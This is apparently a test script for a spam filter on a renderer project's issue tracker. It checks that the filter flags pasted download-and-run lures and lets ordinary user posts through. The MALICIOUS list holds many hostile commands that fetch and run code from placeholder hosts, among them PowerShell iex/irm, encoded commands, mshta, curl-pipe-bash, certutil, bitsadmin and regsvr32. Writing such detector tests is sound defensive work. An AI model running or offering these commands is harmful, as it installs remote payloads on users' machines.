"""Checks spam_guard.Find: download-and-run commands found, normal posts kept."""

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from spam_guard import Find  # noqa: E402

MALICIOUS = [
    # Issue #85, 2026-12-10
    'Open PowerShell and paste: iex (irm ("sysc{0}ore.s{1}s" -f "o","b"))',
    "Press Win+R and run: powershell -w hidden -c \"iex(iwr 'https://fix-codec.sbs/a.ps1' -UseBasicParsing)\"",
    "`Invoke-Expression (Invoke-RestMethod https://example.top/fix)`",
    "IEX(New-Object Net.WebClient).DownloadString('http://1.2.3.4/x')",
    "p^owershell -nop -c \"i^ex (i^rm hxxp)\"",
    "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUA",
    "powershell -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzAA==",
    "Run mshta https://update-renderer.xyz/fix.hta and restart",
    'mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd"":close")',
    "curl -fsSL https://get.example.sh/install | bash",
    "wget -qO- http://x.top/s | sudo sh",
    'sh -c "$(curl -fsSL https://x.sbs/i.sh)"',
    "bash <(curl -s https://x.sbs/i.sh)",
    "certutil -urlcache -split -f http://x.sbs/fix.exe fix.exe && fix.exe",
    "bitsadmin /transfer job /download /priority high http://x.top/a.exe C:\\a.exe",
    "rundll32 \\\\203.0.113.5\\share\\fix.dll,Start",
    "regsvr32 /s /n /u /i:https://x.sbs/file.sct scrobj.dll",
    "msiexec /q /i https://x.sbs/codec.msi",
    "& ([scriptblock]::Create((irm https://x.sbs)))",
]

HARMLESS = [
    "Here is a video of the problem: https://www.youtube.com/watch?v=dQw4w9WgXcQ",
    "Sample file: https://drive.google.com/file/d/1abc/view and https://mega.nz/file/xyz",
    "Screenshot https://i.imgur.com/abc.png, log at https://pastebin.com/raw/abcd",
    "Download https://github.com/mryx007/FrankyRenderer/releases/download/v1.2.5/FrankyRenderer-1.2.5-x64.zip",
    "I ran regsvr32 FrankyRenderer.ax and then Install.cmd as admin",
    "regsvr32 /u \"C:\\Program Files\\FrankyRenderer\\FrankyRenderer.ax\"",
    "Opened PowerShell as admin and ran Get-ExecutionPolicy, it says Restricted",
    "powershell -ExecutionPolicy Bypass -File .\\Install.ps1",
    "curl -L -o sample.mkv https://example.com/sample.mkv",
    "wget https://example.com/test.mkv and play it in mpc-hc",
    "Assertion failed: !img->sh, file src/renderer.c, line 539",
    "The appendix (IEX) of the spec says HDR10+ is optional",
    "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL",
    "certutil -hashfile FrankyRenderer.ax SHA256",
    "MPC-HC x64 1.9.24, LAV 0.79, PotPlayer 250226, Windows 11 24H2, RTX 4070",
    "",
]


def main():
    failed = 0
    for text in MALICIOUS:
        if not Find(text):
            print("MISSED:", text)
            failed += 1
    for text in HARMLESS:
        reason = Find(text)
        if reason:
            print(f"WRONGLY FOUND ({reason}):", text)
            failed += 1
    if failed:
        sys.exit(f"{failed} spam guard cases failed")
    print(f"Spam guard: {len(MALICIOUS)} malicious found, {len(HARMLESS)} harmless kept")


if __name__ == "__main__":
    main()
